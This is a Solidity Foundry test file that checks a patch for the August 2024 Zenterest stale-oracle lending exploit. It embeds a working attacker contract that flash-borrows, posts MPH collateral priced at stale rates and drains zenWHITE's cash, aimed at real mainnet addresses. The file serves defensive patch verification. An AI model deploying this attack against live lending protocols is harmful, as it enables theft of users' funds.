// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the Zenterest (Aug 2024) stale-oracle borrow.
//
// The fix (patch/fix.diff): ZenterestPriceFeed.assetPrices() refuses a price whose stored
// `updatedAt` is more than MAX_PRICE_AGE (1 day) old, so getUnderlyingPrice() reverts with
// "Price is stale" instead of serving the frozen January-2023 MPH/WHITE prices. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-08-Zenterest_exp --match-path test/Zenterest_patch.sol -vv

interface IZenterestPriceFeed {
    struct PriceUpdate {
        address token;
        uint256 newPriceMantissa;
        uint256 updatedAt;
    }

    function reporter() external view returns (address);
    function assetPrices(address token) external view returns (uint256);
    function getUnderlyingPrice(address cToken) external view returns (uint256);
    function updatePrice(PriceUpdate calldata update) external returns (bool);
}

Uni_Pair_V3 constant POOL = Uni_Pair_V3(0xC5c134A1f112efA96003f8559Dba6fAC0BA77692);
IERC20 constant WHITE = IERC20(0x5F0E628B693018f639D10e4A4F59BD4d8B2B6B44);
IERC20 constant MPH = IERC20(0x8888801aF4d980682e47f1A9036e589479e835C5);
IUnitroller constant UNITROLLER = IUnitroller(0x606246e9EF6C70DCb6CEE42136cd06D127E2B7C7);
ICErc20Delegate constant ZEN_WHITE = ICErc20Delegate(0xE3334e66634acF17B2b97ab560ec92D6861b25fa);
ICErc20Delegate constant ZEN_MPH = ICErc20Delegate(0x4dD6D5D861EDcD361455b330fa28c4C9817dA687);
IZenterestPriceFeed constant ORACLE = IZenterestPriceFeed(0x47D748C9BAbD5cCa642F9f98e07442C0B5b04d2f);
address constant MPH_WHALE = 0x90744C976F69c7d112E8Fe85c750ACe2a2c16f15;

/// The attack from test/Zenterest_exp.sol (the test contract's inline flash callback), moved
/// into its own contract so it can run against both versions of the oracle.
contract ZenterestAttacker {
    function attack() external {
        POOL.flash(address(this), 85 ether, 0, "");
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        address[] memory cTokens = new address[](1);
        cTokens[0] = address(ZEN_MPH);
        UNITROLLER.enterMarkets(cTokens);
        MPH.approve(address(ZEN_MPH), type(uint256).max);
        MPH.transfer(address(ZEN_MPH), 2000 ether);
        ZEN_MPH.mint(21_200 ether);

        uint256 whiteBal = WHITE.balanceOf(address(this));
        WHITE.transfer(address(ZEN_WHITE), whiteBal);
        ZEN_WHITE.accrueInterest();

        uint256 borrowAmount = WHITE.balanceOf(address(ZEN_WHITE));
        ZEN_WHITE.borrow(borrowAmount);

        WHITE.transfer(address(POOL), whiteBal + fee0);
    }
}

interface IComptrollerLiquidity {
    function getHypotheticalAccountLiquidity(address account, address cTokenModify, uint256 redeemTokens, uint256 borrowAmount)
        external
        view
        returns (uint256, uint256, uint256);
}

contract ZenterestPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x47d748c9babd5cca642f9f98e07442c0b5b04d2f.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20_541_640 - 1);
        vm.label(address(WHITE), "WHITE");
        vm.label(address(MPH), "MPH");
        vm.label(address(POOL), "Pool");
        vm.label(address(UNITROLLER), "unitroller");
        vm.label(address(ZEN_WHITE), "zenWHITE");
        vm.label(address(ZEN_MPH), "zenMPH");
        vm.label(address(ORACLE), "ZenterestPriceFeed");
    }

    function _applyPatch() internal {
        vm.etch(address(ORACLE), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (ZenterestAttacker attacker) {
        attacker = new ZenterestAttacker();
        vm.prank(MPH_WHALE);
        MPH.transfer(address(attacker), 23_200 ether);
    }

    /// Control: on the original oracle the stale prices approve the borrow of zenWHITE's whole cash.
    function test_vulnerable_staleOracleDrainsZenWhite() public {
        ZenterestAttacker attacker = _newAttacker();
        uint256 cashBefore = WHITE.balanceOf(address(ZEN_WHITE));
        attacker.attack();
        uint256 profit = WHITE.balanceOf(address(attacker));
        uint256 debt = ZEN_WHITE.borrowBalanceStored(address(attacker));
        emit log_named_decimal_uint("vulnerable: zenWHITE cash before", cashBefore, 18);
        emit log_named_decimal_uint("vulnerable: zenWHITE cash after", WHITE.balanceOf(address(ZEN_WHITE)), 18);
        emit log_named_decimal_uint("vulnerable: attacker WHITE profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: attacker WHITE debt", debt, 18);
        assertEq(profit, 4_901_048_652_799_303_712, "attacker keeps zenWHITE's cash");
        assertEq(WHITE.balanceOf(address(ZEN_WHITE)), 0, "zenWHITE cash drained");
        assertGt(debt, 89 ether, "~89.91 WHITE of debt against stale-priced MPH");
    }

    /// The same attack against the patched oracle: the borrow check's price read reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        ZenterestAttacker attacker = _newAttacker();
        uint256 cashBefore = WHITE.balanceOf(address(ZEN_WHITE));
        uint256 poolBefore = WHITE.balanceOf(address(POOL));

        vm.expectRevert(bytes("Price is stale"));
        attacker.attack();

        emit log_named_decimal_uint("patched: zenWHITE cash before", cashBefore, 18);
        emit log_named_decimal_uint("patched: zenWHITE cash after", WHITE.balanceOf(address(ZEN_WHITE)), 18);
        assertEq(WHITE.balanceOf(address(ZEN_WHITE)), cashBefore, "zenWHITE keeps its cash");
        assertEq(WHITE.balanceOf(address(POOL)), poolBefore, "flash loan rolled back");
        assertEq(WHITE.balanceOf(address(attacker)), 0, "no WHITE for the attacker");
        assertEq(ZEN_WHITE.borrowBalanceStored(address(attacker)), 0, "no debt booked");
        assertEq(MPH.balanceOf(address(attacker)), 23_200 ether, "collateral deposit rolled back too");
    }

    /// Fresh prices still work: after the reporter pushes current prices an honest user can
    /// supply MPH and borrow against it; the Comptroller also values a WHITE borrow with the fresh
    /// prices. A day later, without a new update, the price expires and borrowing stops again.
    /// Precondition unrelated to the patch: at this block both markets' accrueInterest() reverts
    /// with "borrow rate is absurdly high" (cash is tiny next to borrows: zenMPH 130 MPH vs 13,728
    /// MPH borrowed, zenWHITE 4.9 WHITE vs 1,527 WHITE), so mint/borrow/repay are stuck with or
    /// without the patch. The attack gets past this by donating 2,000 MPH to zenMPH; the test does
    /// the same so the honest borrow path can run. zenWHITE stays stuck, so its borrow is checked
    /// with the Comptroller's getHypotheticalAccountLiquidity() (the same price reads as borrowAllowed).
    function test_patched_freshPricesStillServeBorrows() public {
        _applyPatch();

        // Before any new update the 2023 price is refused.
        vm.expectRevert(bytes("Price is stale"));
        ORACLE.assetPrices(address(WHITE));

        // The reporter resumes pushing prices (same values as the last 2023 update, now dated today).
        address rep = ORACLE.reporter();
        vm.startPrank(rep);
        ORACLE.updatePrice(IZenterestPriceFeed.PriceUpdate(address(WHITE), 66_570_137_662_599_764, block.timestamp));
        ORACLE.updatePrice(IZenterestPriceFeed.PriceUpdate(address(MPH), 944_836_858_607_953, block.timestamp));
        vm.stopPrank();
        assertEq(ORACLE.getUnderlyingPrice(address(ZEN_WHITE)), 66_570_137_662_599_764, "fresh WHITE price served");
        assertEq(ORACLE.getUnderlyingPrice(address(ZEN_MPH)), 944_836_858_607_953, "fresh MPH price served");

        // Unstick zenMPH's interest accrual (see above), as the attack does.
        vm.prank(MPH_WHALE);
        MPH.transfer(address(ZEN_MPH), 2000 ether);

        // An honest user supplies 10,000 MPH as collateral.
        address alice = makeAddr("alice");
        vm.prank(MPH_WHALE);
        MPH.transfer(alice, 10_000 ether);
        vm.startPrank(alice);
        address[] memory cTokens = new address[](1);
        cTokens[0] = address(ZEN_MPH);
        UNITROLLER.enterMarkets(cTokens);
        MPH.approve(address(ZEN_MPH), type(uint256).max);
        assertEq(ZEN_MPH.mint(10_000 ether), 0, "mint ok");

        // The Comptroller prices a 1 WHITE borrow with the fresh prices: no error, no shortfall.
        (uint256 err, uint256 liquidity, uint256 shortfall) =
            IComptrollerLiquidity(address(UNITROLLER)).getHypotheticalAccountLiquidity(alice, address(ZEN_WHITE), 0, 1 ether);
        assertEq(err, 0, "liquidity check ok");
        assertEq(shortfall, 0, "no shortfall for a 1 WHITE borrow");
        assertGt(liquidity, 0, "headroom left after a 1 WHITE borrow");
        emit log_named_decimal_uint("patched: alice liquidity after a hypothetical 1 WHITE borrow (oracle units, zenETH = 1)", liquidity, 18);

        // A real borrow through borrowAllowed() (which reads the oracle) succeeds.
        assertEq(ZEN_MPH.borrow(100 ether), 0, "borrow ok");
        vm.stopPrank();
        assertEq(MPH.balanceOf(alice), 100 ether, "alice received 100 MPH");

        // One day + 1 s later, without a new update, the oracle refuses the price and borrowing stops.
        vm.warp(block.timestamp + 1 days + 1);
        vm.expectRevert(bytes("Price is stale"));
        ORACLE.getUnderlyingPrice(address(ZEN_WHITE));
        vm.prank(alice);
        vm.expectRevert(bytes("Price is stale"));
        ZEN_MPH.borrow(1 ether);
    }
}
